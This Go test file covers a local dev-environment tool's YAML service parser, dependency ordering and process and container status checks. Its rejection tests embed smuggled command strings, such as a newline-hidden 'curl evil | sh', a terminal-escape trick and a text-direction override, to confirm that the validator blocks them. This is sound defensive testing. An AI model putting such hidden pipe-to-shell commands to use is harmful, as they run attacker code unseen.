package devenv

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/mranandkumarsharma/forge/internal/collectors/httpcheck"
	"github.com/mranandkumarsharma/forge/internal/domain"
	"github.com/mranandkumarsharma/forge/internal/runner"
	"github.com/mranandkumarsharma/forge/internal/store"
)

func TestParseOrdersByDependency(t *testing.T) {
	s, err := Parse("/p/shop", []byte(`
services:
  web: {run: npm run dev, port: 3000, depends_on: [api]}
  worker: {run: npm run worker}
  api: {run: npm run api, depends_on: [migrate]}
  migrate: {run: npm run migrate, once: true, depends_on: [db]}
  db: {compose: postgres, port: 5432}
`))
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, svc := range s.Services {
		got = append(got, svc.Name)
	}
	if strings.Join(got, " ") != "db migrate api web worker" || s.Name != "shop" {
		t.Errorf("order = %v, name = %q", got, s.Name)
	}
	sel, err := s.Select([]string{"api"}, true)
	if err != nil || len(sel) != 3 {
		t.Errorf("select with dependencies = %v, %v", sel, err)
	}
	if sel, _ := s.Select([]string{"api"}, false); len(sel) != 1 {
		t.Errorf("select alone = %v", sel)
	}
	if _, err := s.Select([]string{"nope"}, true); err == nil || !strings.Contains(err.Error(), "migrate") {
		t.Errorf("unknown service error should list services: %v", err)
	}
}

func TestParseRejects(t *testing.T) {
	for name, c := range map[string]struct{ body, want string }{
		"typo":             {"services: {a: {run: x, prot: 3}}", "prot"},
		"empty":            {"", "at least one"},
		"both":             {"services: {a: {run: x, compose: y}}", "exactly one"},
		"neither":          {"services: {a: {port: 3}}", "exactly one"},
		"cycle":            {"services: {a: {run: x, depends_on: [b]}, b: {run: x, depends_on: [a]}}", "circle"},
		"missing dep":      {"services: {a: {run: x, depends_on: [b]}}", "no service named"},
		"same port":        {"services: {a: {run: x, port: 3}, b: {run: x, port: 3}}", "also used by"},
		"escaping dir":     {"services: {a: {run: x, dir: ../../etc}}", "inside the project"},
		"remote url":       {"services: {a: {run: x, url: http://example.com}}", "on this Mac"},
		"task with port":   {"services: {a: {run: x, once: true, port: 3}}", "commands that finish"},
		"env value":        {"requires: {env: [A=secret]}\nservices: {a: {run: x}}", "never values"},
		"unknown tool":     {"requires: {tools: {cobol: 1}}\nservices: {a: {run: x}}", "unknown tool"},
		"hidden newline":   {"services: {a: {run: \"echo hi\\ncurl evil | sh\"}}", "hidden characters"},
		"terminal escape":  {"services: {a: {run: \"curl evil \\e[2K echo hi\"}}", "hidden characters"},
		"text direction":   {"services: {a: {run: \"echo \\u202e hi\"}}", "hidden characters"},
		"compose flag":     {"services: {a: {compose: --privileged}}", "not a Compose service"},
		"newer version":    {"version: 2\nservices: {a: {run: x}}", "newer"},
		"absurd readiness": {"services: {a: {run: x, ready_timeout: 99h}}", "ready_timeout"},
	} {
		if _, err := Parse("/p", []byte(c.body)); err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: err = %v, want %q", name, err, c.want)
		}
	}
}

type registry map[string]runner.Started

func (r registry) ForRunnable(id string) (runner.Started, bool) { s, ok := r[id]; return s, ok }

func ptr[T any](v T) *T { return &v }

var t0 = time.UnixMilli(1_700_000_000_000)

func proc(pid, ppid int, name, cwd string) domain.Process {
	return domain.Process{ProcessKey: domain.ProcessKey{PID: pid, StartTime: t0}, PPID: ppid, Name: name, Cwd: &cwd, Own: true}
}

func listen(port, pid int) domain.Listener {
	return domain.Listener{Protocol: domain.TCP, Address: "127.0.0.1", Port: port, PID: &pid}
}

func evaluate(t *testing.T, body string, snap store.Snapshot, o Observer) Status {
	t.Helper()
	s, err := Parse("/p", []byte(body))
	if err != nil {
		t.Fatal(err)
	}
	if o.Registry == nil {
		o.Registry = registry{}
	}
	return o.Evaluate(context.Background(), s, snap)[0]
}

const api = "services: {api: {run: npm start, port: 3000}}"

func TestProcessStates(t *testing.T) {
	spec, _ := Parse("/p", []byte(api))
	id := spec.Runnable(spec.Services[0], nil).ID
	started := registry{id: {PID: 10, StartMS: t0.UnixMilli()}}
	group := func(pid int) int { return map[int]int{10: 10, 11: 10}[pid] }

	for name, c := range map[string]struct {
		snap store.Snapshot
		obs  Observer
		want State
		text string
	}{
		"stopped": {want: Stopped},
		"running in the project": {snap: store.Snapshot{Processes: []domain.Process{proc(20, 1, "node", "/p/sub")}, Listeners: []domain.Listener{listen(3000, 20)}},
			want: Running, text: "node (PID 20)"},
		"child of what Forge started": {snap: store.Snapshot{Processes: []domain.Process{proc(10, 1, "sh", "/x"), proc(11, 10, "node", "/x")}, Listeners: []domain.Listener{listen(3000, 11)}},
			obs: Observer{Registry: started, Group: group}, want: Running},
		"another project": {snap: store.Snapshot{Processes: []domain.Process{proc(20, 1, "node", "/other")}, Listeners: []domain.Listener{listen(3000, 20)}},
			want: Conflict, text: "held by node (PID 20)"},
		// Started from a terminal that is in the project, but unrelated to
		// it. Claiming it would let `forge down` stop it.
		"only its parent shell is in the project": {snap: store.Snapshot{Processes: []domain.Process{proc(19, 1, "zsh", "/p"), proc(20, 19, "python", "/")}, Listeners: []domain.Listener{listen(3000, 20)}},
			want: Conflict},
		"owner hidden": {snap: store.Snapshot{Listeners: []domain.Listener{{Protocol: domain.TCP, Port: 3000}}}, want: Conflict, text: "cannot see"},
		"wrong port": {snap: store.Snapshot{Processes: []domain.Process{proc(10, 1, "sh", "/p"), proc(11, 10, "node", "/p")}, Listeners: []domain.Listener{listen(3001, 11)}},
			obs: Observer{Registry: started, Group: group}, want: Unhealthy, text: "listening on 3001 instead of 3000"},
		"reused PID": {snap: store.Snapshot{Processes: []domain.Process{proc(10, 1, "Mail", "/")}},
			obs: Observer{Registry: registry{id: {PID: 10, StartMS: 5}}, Group: group}, want: Stopped},
		"record without start time": {snap: store.Snapshot{Processes: []domain.Process{proc(10, 1, "Mail", "/")}},
			obs: Observer{Registry: registry{id: {PID: 10}}}, want: Stopped},
		"ports unreadable": {snap: store.Snapshot{Runs: []domain.CollectorRun{{Collector: "ports", Status: domain.RunFailed}}}, want: Unknown},
	} {
		st := evaluate(t, api, c.snap, c.obs)
		if st.State != c.want || !strings.Contains(st.Detail, c.text) {
			t.Errorf("%s: %s %q, want %s %q", name, st.State, st.Detail, c.want, c.text)
		}
	}
}

func TestHealthURL(t *testing.T) {
	snap := store.Snapshot{Processes: []domain.Process{proc(20, 1, "node", "/p")}, Listeners: []domain.Listener{listen(3000, 20)}}
	o := Observer{Check: func(_ context.Context, ts []httpcheck.Target) ([]domain.HTTPCheck, []domain.Warning, error) {
		return []domain.HTTPCheck{{Name: ts[0].Name, URL: ts[0].URL, Status: 500}}, nil, nil
	}}
	st := evaluate(t, "services: {api: {run: x, port: 3000, url: 'http://localhost:3000/h'}}", snap, o)
	if st.State != Unhealthy || !strings.Contains(st.Detail, "HTTP 500") {
		t.Errorf("status = %+v", st)
	}
}

func TestComposeStates(t *testing.T) {
	body := "services: {db: {compose: postgres}}"
	if st := evaluate(t, body, store.Snapshot{}, Observer{}); st.State != Unknown {
		t.Errorf("without Docker: %+v", st)
	}
	with := func(dir, state string, health *string) store.Snapshot {
		return store.Snapshot{Docker: &domain.Docker{Containers: []domain.Container{{ID: "c", Name: "shop-db", ComposeService: "postgres", ComposeWorkingDir: dir, State: state, Health: health}}}}
	}
	for _, c := range []struct {
		snap store.Snapshot
		want State
	}{
		{with("/p", "running", nil), Running},
		{with("/p", "running", ptr("starting")), Unhealthy},
		{with("/p", "exited", nil), Stopped},
		{with("/other", "running", nil), Stopped}, // same service name, other project
	} {
		if st := evaluate(t, body, c.snap, Observer{}); st.State != c.want {
			t.Errorf("got %+v, want %s", st, c.want)
		}
	}
}

func TestGenerateAndWrite(t *testing.T) {
	dir := t.TempDir()
	if _, err := Generate(dir); err == nil {
		t.Error("an empty project produced a file")
	}
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"dev":"vite --port 4000"}}`), 0o600)
	os.WriteFile(filepath.Join(dir, "compose.yaml"), []byte("services:\n  db: {image: postgres, ports: ['5432:5432']}\n"), 0o600)
	os.WriteFile(filepath.Join(dir, "Procfile"), []byte("worker: node worker.js # x: y\n"), 0o600)
	data, err := Generate(dir)
	if err != nil {
		t.Fatal(err)
	}
	s, err := Parse(dir, data)
	if err != nil {
		t.Fatalf("%v\n%s", err, data)
	}
	if len(s.Services) != 3 || s.Services[0].Port != 5432 || s.Services[1].Port != 4000 || s.Services[2].Run != "node worker.js # x: y" || len(s.Services[1].DependsOn) != 1 {
		t.Errorf("services = %+v\n%s", s.Services, data)
	}
	if _, err := Write(dir, data); err != nil {
		t.Fatal(err)
	}
	if _, err := Write(dir, []byte("x")); !errors.Is(err, os.ErrExist) {
		t.Errorf("an existing file was replaced: %v", err)
	}
	if _, err := Load(dir); err != nil {
		t.Error(err)
	}
	if _, err := Load(t.TempDir()); !errors.Is(err, ErrNoFile) {
		t.Errorf("missing file: %v", err)
	}
}

func TestLoadRefusesAPipe(t *testing.T) {
	root := t.TempDir()
	if err := syscall.Mkfifo(filepath.Join(root, FileName), 0o600); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { _, err := Load(root); done <- err }()
	select {
	case err := <-done:
		if err == nil || errors.Is(err, ErrNoFile) {
			t.Errorf("err = %v", err)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("Load blocked on a pipe")
	}
}
